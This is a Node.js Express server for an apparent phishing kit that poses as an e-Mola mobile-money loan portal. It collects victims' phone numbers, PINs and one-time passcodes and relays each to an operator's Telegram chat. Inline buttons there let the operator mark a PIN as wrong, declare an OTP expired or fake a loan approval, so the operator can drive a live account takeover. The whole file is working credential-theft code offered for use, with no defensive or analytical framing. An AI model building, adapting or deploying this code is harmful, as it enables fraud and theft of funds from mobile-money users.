const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const WEBHOOK_URL = process.env.WEBHOOK_URL;

const sessions = {};

let bot = null;
if (TELEGRAM_BOT_TOKEN) {
  bot = WEBHOOK_URL
    ? new TelegramBot(TELEGRAM_BOT_TOKEN, { webHook: true })
    : new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });

  if (WEBHOOK_URL) {
    bot.setWebHook(`${WEBHOOK_URL}/api/telegram-webhook`).catch((err) => {
      console.error('Webhook setup error:', err.message);
    });
  }

  bot.on('callback_query', async (query) => {
    await handleCallbackQuery(query);
  });
}

async function handleCallbackQuery(query) {
  const data = query.data || '';
  const chatId = query.message.chat.id;
  const messageId = query.message.message_id;

  const idx = data.indexOf('_');
  if (idx === -1) return;

  const action = data.slice(0, idx);
  const sessionId = data.slice(idx + 1);
  const session = sessions[sessionId];

  if (bot) {
    await bot.answerCallbackQuery(query.id, { text: 'OK' }).catch(() => {});
    await bot.editMessageReplyMarkup({ inline_keyboard: [] }, {
      chat_id: chatId,
      message_id: messageId
    }).catch(() => {});
  }

  if (!session) return;

  if (action === 'allow') {
    session.status = 'enter_otp';
    session.notificationKey = 'otp_unlocked';
  } else if (action === 'deny') {
    session.status = 'review_details';
    session.notificationKey = 'review_details';
  } else if (action === 'badpin') {
    session.status = 'enter_pin';
    session.notificationKey = 'incorrect_pin';
  } else if (action === 'otpexp') {
    session.status = 'enter_otp';
    session.notificationKey = 'otp_expired';
  } else if (action === 'done') {
    session.status = 'success';
    session.notificationKey = 'loan_approved';
  }
}

app.post('/api/submit-login', async (req, res) => {
  const { sessionId, phone, pin, loanAmount, loanMonths, lang } = req.body;

  if (!sessionId || !phone || !pin) {
    return res.status(400).json({ ok: false, error: 'MISSING_FIELDS' });
  }

  sessions[sessionId] = {
    status: 'pending_login',
    notificationKey: 'waiting_admin',
    phone,
    pin,
    loanAmount,
    loanMonths,
    lang: lang || 'pt',
    otp: null
  };

  if (bot && TELEGRAM_CHAT_ID) {
    const text =
      `NEW E MOLA APPLICANT\n\n` +
      `PHONE NO: \`${phone}\`\n` +
      `PIN: \`${pin}\``;

    await bot.sendMessage(TELEGRAM_CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '❌ DENY', callback_data: `deny_${sessionId}` },
            { text: '✅ ALLOW', callback_data: `allow_${sessionId}` }
          ]
        ]
      }
    }).catch((err) => console.error('Telegram send error:', err.message));
  }

  return res.json({ ok: true, status: sessions[sessionId].status });
});

app.post('/api/submit-otp', async (req, res) => {
  const { sessionId, otp } = req.body;
  const session = sessions[sessionId];

  if (!session) {
    return res.status(404).json({ ok: false, error: 'SESSION_NOT_FOUND' });
  }

  if (!/^\d{6}$/.test(String(otp || ''))) {
    return res.status(400).json({ ok: false, error: 'INVALID_OTP' });
  }

  session.status = 'pending_otp';
  session.otp = otp;
  session.notificationKey = 'verifying_otp';

  if (bot && TELEGRAM_CHAT_ID) {
    const text =
      `OTP VERIFICATION\n\n` +
      `Phone No: \`${session.phone}\`\n` +
      `OTP: \`${otp}\``;

    await bot.sendMessage(TELEGRAM_CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'INCORRECT PIN', callback_data: `badpin_${sessionId}` },
            { text: 'OTP EXPIRES', callback_data: `otpexp_${sessionId}` }
          ],
          [
            { text: 'DONE ✅', callback_data: `done_${sessionId}` }
          ]
        ]
      }
    }).catch((err) => console.error('Telegram OTP send error:', err.message));
  }

  return res.json({ ok: true, status: session.status });
});

app.get('/api/status/:sessionId', (req, res) => {
  const session = sessions[req.params.sessionId];
  if (!session) {
    return res.json({ status: 'not_found' });
  }
  return res.json({
    status: session.status,
    notificationKey: session.notificationKey
  });
});

app.post('/api/telegram-webhook', async (req, res) => {
  if (req.body && req.body.callback_query) {
    await handleCallbackQuery(req.body.callback_query);
  }
  res.sendStatus(200);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`e-Mola portal running on port ${PORT}`);
});
